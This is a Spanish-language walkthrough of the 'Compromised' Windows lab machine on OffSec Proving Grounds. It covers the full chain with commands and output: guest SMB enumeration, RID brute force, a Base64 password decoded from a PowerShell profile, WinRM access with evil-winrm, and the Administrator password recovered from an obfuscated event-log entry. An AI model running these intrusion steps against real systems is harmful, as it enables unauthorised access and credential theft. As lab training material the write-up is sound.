---
icon: windows
---

# Compromised

### Resumen

#### Detalles

| Campo                 | Detalle                |
| --------------------- | ---------------------- |
| **Nombre**            | Compromised            |
| **Sistema Operativo** | Windows                |
| **Plataforma**        | OffSec Proving Grounds |
| **Fecha**             | 12/11/2026             |
| **IP Objetivo**       | 192.168.143.152        |

#### Executive Summary

La máquina **Compromised** es un servidor Windows autónomo que permitió comprometer el sistema completo a partir de un recurso compartido accesible con la cuenta `guest`. El servidor aceptaba autenticación de invitado en SMB, lo que daba lectura sobre los recursos `Scripts$` y `Users$`, este último con el contenido de los perfiles de usuario.

Dentro del perfil del usuario `scripting` había un `profile.ps1` que definía una contraseña codificada en Base64. Al decodificarla se obtuvo acceso por **WinRM** como ese usuario.

Ya en el sistema, un script de diagnóstico en `C:\Troubleshooting` exportaba el registro de eventos de PowerShell a CSV. Ese registro conservaba una llamada a `powershell.exe -Enc` lanzada por el administrador, y al deshacer las capas de Base64 y compresión GZip apareció la contraseña de **Administrator**, con la que se obtuvo acceso total por WinRM.

**Impacto:** compromiso total del servidor, incluyendo acceso como Administrator, debido a la autenticación de invitado habilitada en SMB, a contraseñas codificadas en Base64 dentro de scripts y a credenciales conservadas en el registro de eventos de PowerShell.

#### Técnicas

* SMB Enumeration (guest access)
* User Enumeration (RID brute force)
* Credential Disclosure (`profile.ps1`, Base64)
* Event Log Credential Harvesting (PowerShell event log)
* Remote Access (WinRM, `evil-winrm`)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering

```bash
> sudo nmap -sS -Pn -n -vv -p- --min-rate 5000 192.168.143.152
```

Detección de servicios y versiones de los puertos descubiertos

```bash
> nmap -sCV -Pn -n -v -p80,135,139,443,445,5985,49666 192.168.143.152
```

```
PORT      STATE SERVICE       VERSION
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
443/tcp   open  ssl/https?
| ssl-cert: Subject: commonName=PowerShellWebAccessTestWebSite
| Issuer: commonName=PowerShellWebAccessTestWebSite
| Not valid before: 2021-06-01T08:00:08
|_Not valid after:  2021-08-30T08:00:08
445/tcp   open  microsoft-ds?
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49666/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
```

| Puerto    | Servicio      | Versión                                 |
| --------- | ------------- | --------------------------------------- |
| 80/tcp    | http          | Microsoft IIS httpd 10.0                |
| 135/tcp   | msrpc         | Microsoft Windows RPC                   |
| 139/tcp   | netbios-ssn   | Microsoft Windows netbios-ssn           |
| 443/tcp   | ssl/https?    | -                                       |
| 445/tcp   | microsoft-ds? | -                                       |
| 5985/tcp  | http          | Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP) |
| 49666/tcp | msrpc         | Microsoft Windows RPC                   |

No hay Kerberos ni LDAP, así que la máquina no es un Controlador de Dominio. Los puntos de ataque son la web (80 y 443), SMB (139 y 445) y WinRM (5985).

#### Enumeration

##### Web

Fuzzing de archivos con extensión `.axd` sobre el servidor IIS

```bash
> ffuf -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u "http://192.168.143.152/FUZZ.axd"

trace   
webadmin
```

* Se encontraron `trace.axd` y `webadmin.axd`, pero ninguno de los dos dio nada aprovechable.
* El certificado del puerto 443 está emitido para `PowerShellWebAccessTestWebSite`, lo que apunta a una instalación de **PowerShell Web Access**.

<figure><img src="../../../.gitbook/assets/Salida de nmap con el certificado del puerto 443.png" alt="Salida de nmap con el certificado del puerto 443"><figcaption><p>El commonName del certificado revela una instalacion de PowerShell Web Access</p></figcaption></figure>

* El portal responde en `/pswa/en-US/logon.aspx`, pero pide credenciales, así que se dejó aparcado.

<figure><img src="../../../.gitbook/assets/Formulario de login de Windows PowerShell Web Access.png" alt="Formulario de login de Windows PowerShell Web Access"><figcaption><p>El portal de PowerShell Web Access pide usuario, contraseña y equipo destino</p></figcaption></figure>

##### SMB

```bash
> nxc smb 192.168.143.152
```

<figure><img src="../../../.gitbook/assets/Salida de nxc mostrando el nombre COMPROMISED y signing False.png" alt="Salida de nxc mostrando el nombre COMPROMISED y signing False"><figcaption><p>El servidor se identifica como COMPROMISED, con el firmado SMB deshabilitado</p></figcaption></figure>

* Se deniega la autenticación nula.

```bash
> nxc smb 192.168.143.152 -u '' -p ''
compromised\: STATUS_ACCESS_DENIED
```

* Se permite la autenticación como `guest`.

```bash
> nxc smb 192.168.143.152 -u 'guest' -p ''
[+] compromised\guest: 
```

Enumeración de recursos compartidos con la cuenta de invitado

```bash
> nxc smb 192.168.143.152 -u 'guest' -p '' --shares

Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
IPC$            READ            Remote IPC
Scripts$        READ
Users$          READ
```

**Recursos accesibles para `guest`**: `IPC$`, `Scripts$` y `Users$`

* La enumeración de usuarios por la vía convencional no funciona, pero sí mediante fuerza bruta de RID.

```bash
> nxc smb 192.168.143.152 -u 'guest' -p '' --rid-brute

500: COMPROMISED\Administrator (SidTypeUser)
501: COMPROMISED\Guest (SidTypeUser)
503: COMPROMISED\DefaultAccount (SidTypeUser)
504: COMPROMISED\WDAGUtilityAccount (SidTypeUser)
513: COMPROMISED\None (SidTypeGroup)
1000: COMPROMISED\scripting (SidTypeUser)
```

**Usuarios enumerados**: `Administrator` y `scripting`

* Se comprobó también que el host era vulnerable a coerción de autenticación (PetitPotam, PrinterBug y MSEven) y se lanzó `responder` para capturar el hash, sin resultado.

```bash
> nxc smb 192.168.143.152 -u 'guest' -p '' -M coerce_plus
VULNERABLE, PetitPotam
VULNERABLE, PrinterBug
VULNERABLE, MSEven
```

* El recurso `Scripts$` contiene cuatro scripts de PowerShell. Se descargaron todos y ninguno contiene credenciales ni nada aprovechable.

```bash
> smbclient "//192.168.143.152/Scripts$" -U 'guest%'
smb: \> ls
defrag.ps1                          A       49  Tue Jun  1 16:57:45 2021
fix-printservers.ps1                A      283  Tue Jun  1 16:57:45 2021
install-features.ps1                A       81  Tue Jun  1 16:57:45 2021
purge-temp.ps1                      A      105  Tue Jun  1 16:57:45 2021
```

* Por la cantidad de archivos que contiene `Users$` se recorrió con `smbmap` en lugar de a mano.

```bash
> smbmap -H 192.168.143.152 -u 'guest' -p '' -r
```

<figure><img src="../../../.gitbook/assets/Listado recursivo de smbmap sobre los recursos compartidos.png" alt="Listado recursivo de smbmap sobre los recursos compartidos"><figcaption><p>smbmap recorre IPC$, Scripts$ y Users$ con la cuenta de invitado</p></figcaption></figure>

* La flag del usuario local está en `Users$\scripting\Desktop`, pero no es accesible con `guest`.

<figure><img src="../../../.gitbook/assets/Listado del escritorio de scripting mostrando local.txt y README.txt.png" alt="Listado del escritorio de scripting mostrando local.txt y README.txt"><figcaption><p>El escritorio de scripting contiene local.txt y README.txt, no legibles como guest</p></figcaption></figure>

**Resultado:** En `Users$\scripting\Documents\WindowsPowerShell\` hay un `profile.ps1` que sí es legible.

### Explotación

#### Foothold

* **Vulnerabilidad:** SMB Guest Access (lectura del recurso `Users$`) > Credential Disclosure (contraseña codificada en Base64 dentro de `profile.ps1`)
* **Exploit:** `smbmap`, `evil-winrm`
* **Procedimiento:**

1. **Se lee el `profile.ps1` del perfil de `scripting`**: El script define la contraseña del usuario mediante una cadena Base64 que decodifica en tiempo de ejecución.

```powershell
$password = ConvertTo-SecureString "$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('RgByAGkAZQBuAGQAcwBEAG8AbgB0AEwAZQB0AEYAcgBpAGUAbgBkAHMAQgBhAHMAZQA2ADQAUABhAHMAcwB3AG8AcgBkAHMA')))" -AsPlainText -Force
```

<figure><img src="../../../.gitbook/assets/Contenido del archivo profile.ps1 con la cadena Base64.png" alt="Contenido del archivo profile.ps1 con la cadena Base64"><figcaption><p>El profile.ps1 guarda la contraseña codificada en Base64</p></figcaption></figure>

2. **Se decodifica la cadena**: La cadena está en UTF-16, que es lo que espera `[System.Text.Encoding]::Unicode`.

```bash
> echo 'RgByAGkAZQBuAGQAcwBEAG8AbgB0AEwAZQB0AEYAcgBpAGUAbgBkAHMAQgBhAHMAZQA2ADQAUABhAHMAcwB3AG8AcgBkAHMA' | base64 -d
FriendsDontLetFriendsBase64Passwords
```

<figure><img src="../../../.gitbook/assets/Terminal decodificando la cadena Base64 del profile.ps1.png" alt="Terminal decodificando la cadena Base64 del profile.ps1"><figcaption><p>La cadena Base64 revela la contraseña en claro</p></figcaption></figure>

_Credenciales obtenidas:_ `scripting:FriendsDontLetFriendsBase64Passwords`

3. **Se accede por WinRM**: El puerto 5985 estaba abierto desde el escaneo inicial, así que se prueba la credencial contra ese servicio.

```bash
> evil-winrm -i 192.168.143.152 -u "scripting" -p "FriendsDontLetFriendsBase64Passwords"
```

<figure><img src="../../../.gitbook/assets/Sesion de Evil-WinRM establecida como el usuario scripting.png" alt="Sesion de Evil-WinRM establecida como el usuario scripting"><figcaption><p>Conexion por WinRM con las credenciales del profile.ps1</p></figcaption></figure>

Se obtuvo una shell como: `scripting`

* **Evidencia:** (`local.txt`)

<figure><img src="../../../.gitbook/assets/Contenido del archivo local.txt leido como scripting.png" alt="Contenido del archivo local.txt leido como scripting"><figcaption><p>Lectura de la flag local.txt desde la cuenta de scripting</p></figcaption></figure>

#### Privesc

En el escritorio del usuario hay un `README.txt` con un aviso del administrador: que dejen de guardar contraseñas en los scripts, que codificar no es cifrar y que esa información se puede sacar de los logs. Esa última frase es la que marca el camino.

* **Vulnerabilidad:** Event Log Credential Harvesting (el registro de eventos de PowerShell conserva una llamada `powershell.exe -Enc` lanzada por `Administrator` con su propia contraseña dentro)
* **Exploit:** `evil-winrm`
* **Procedimiento:**

1. **Se lee el aviso del escritorio**: El mensaje apunta directamente a los registros como fuente de credenciales.

<figure><img src="../../../.gitbook/assets/Contenido del archivo README.txt con el aviso del equipo de seguridad.png" alt="Contenido del archivo README.txt con el aviso del equipo de seguridad"><figcaption><p>El aviso del administrador señala que la informacion se puede sacar de los logs</p></figcaption></figure>

2. **Se ejecuta el script de diagnóstico de `C:\Troubleshooting`**: El script vuelca el registro de eventos de PowerShell a un CSV en la misma carpeta.

```powershell
Get-EventLog -LogName 'Windows Powershell' | Export-CSV C:\Troubleshooting\powershell-logs.csv
```

Se generó el archivo: `C:\Troubleshooting\powershell-logs.csv`

3. **Se revisa el CSV**: Entre las entradas aparece una ejecución de `powershell.exe` con los parámetros `-NoP -NonI -W Hidden -Exec Bypass -Enc` y un comando codificado muy largo.

<figure><img src="../../../.gitbook/assets/Entrada del registro de eventos con la llamada a powershell.exe y el parametro -.png" alt="Entrada del registro de eventos con la llamada a powershell.exe y el parametro -Enc"><figcaption><p>El registro conserva la llamada a powershell.exe con el comando codificado</p></figcaption></figure>

4. **Se deshacen las capas de ofuscación**: Al decodificar el Base64 del `-Enc` aparece un script que monta sus comandos a partir de arrays numéricos almacenados en `$Owned` y de un bloque Base64 en `$Decoded`. Los arrays numéricos dan cadenas como `Start-Sleep -Seconds 5`, y el bloque de `$Decoded` son datos comprimidos: se cargan en un `MemoryStream`, se descomprimen con `GZipStream` y se leen con `StreamReader`.

```bash
> echo "JABPAHcAbgBlAGQAIAA9ACAAQAAoACkAOwAkAE8Adw..." | base64 -d
```

<figure><img src="../../../.gitbook/assets/Terminal mostrando el script decodificado con los bloques Owned y Decoded.png" alt="Terminal mostrando el script decodificado con los bloques Owned y Decoded"><figcaption><p>El comando decodificado construye el contenido a partir de arrays numericos y un bloque GZip</p></figcaption></figure>

_Credenciales obtenidas:_ `Administrator:TheShellIsMightierThanTheSword!`

5. **Se accede por WinRM como `Administrator`**: La contraseña lleva un `!` al final, que hay que escapar en bash.

```bash
> evil-winrm -i 192.168.143.152 -u "Administrator" -p "TheShellIsMightierThanTheSword\!"
```

Se obtuvo acceso como: `Administrator`

* **Evidencia:** (`proof.txt`)

<figure><img src="../../../.gitbook/assets/Contenido del archivo proof.txt leido como Administrator.png" alt="Contenido del archivo proof.txt leido como Administrator"><figcaption><p>Lectura de la flag proof.txt desde la cuenta de Administrator</p></figcaption></figure>

#### Notes

* La IP objetivo durante la resolución fue `192.168.143.152` y la IP de la VPN del atacante `192.168.45.166`. Ambas cambian al reiniciar la máquina.
* La contraseña de `Administrator` termina en `!`, así que en bash hay que escaparla (`\!`) o pasarla entre comillas simples.
* El `local.txt` se ve desde SMB con la cuenta `guest` pero no se puede leer, así que no sirve de atajo: hay que pasar por WinRM.
